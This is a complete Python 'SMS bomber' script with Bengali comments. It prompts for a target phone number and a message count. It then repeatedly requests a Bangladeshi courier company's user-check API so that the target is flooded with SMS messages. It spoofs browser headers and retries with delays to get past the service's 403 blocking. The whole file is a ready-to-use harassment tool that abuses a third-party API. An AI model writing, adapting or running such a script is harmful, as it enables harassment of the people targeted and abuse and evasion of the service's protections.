import requests
import time
import os

def clear_screen():
    os.system('clear')

def start_bombing():
    clear_screen()
    print("--- BD SMS BOMBER (Count Control) ---")
    
    # টার্গেট নাম্বার ইনপুট
    target = input("Enter Target Number (e.g. 01906xxxxxx): ")
    
    # এসএমএস সংখ্যা নিয়ন্ত্রণ করার জন্য কাউন্ট ইনপুট
    try:
        sms_limit = int(input("How many SMS do you want to send? : "))
    except ValueError:
        print("Invalid number! Setting default to 5.")
        sms_limit = 5
    
    # REDX এর জন্য ৮৮ সহ নাম্বার ফরম্যাট করা
    if not target.startswith("88"):
        redx_target = "88" + target
    else:
        redx_target = target

    url = f"https://api.redx.com.bd/v4/redx/does-user-exist?phoneNumber={redx_target}"

    # ৪০৩ এরর এড়াতে হেডার্স
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
        "Accept": "application/json",
        "Referer": "https://redx.com.bd/",
        "Origin": "https://redx.com.bd"
    }

    print(f"\nStarting on {target}... Limit: {sms_limit} SMS\n")

    sent_count = 0
    while sent_count < sms_limit:
        try:
            # সঠিক হেডার্স সহ রিকোয়েস্ট পাঠানো
            response = requests.get(url, headers=headers, timeout=10)
            
            if response.status_code == 200:
                sent_count += 1
                print(f"[{sent_count}] SMS Sent Success!")
            elif response.status_code == 403:
                print(f"Failed! Status: 403 (Server Blocked). Retrying in 5 seconds...")
                time.sleep(5) # ব্লক হলে একটু বেশি সময় অপেক্ষা করা
            else:
                print(f"[{sent_count+1}] Failed! Status: {response.status_code}")
                
        except Exception as e:
            print(f"Error: {e}")
        
        # ২ সেকেন্ড বিরতি যাতে ব্লক না করে
        time.sleep(2)

    print(f"\n--- Task Completed! Total {sent_count} SMS Sent ---")

if __name__ == "__main__":
    start_bombing()
    
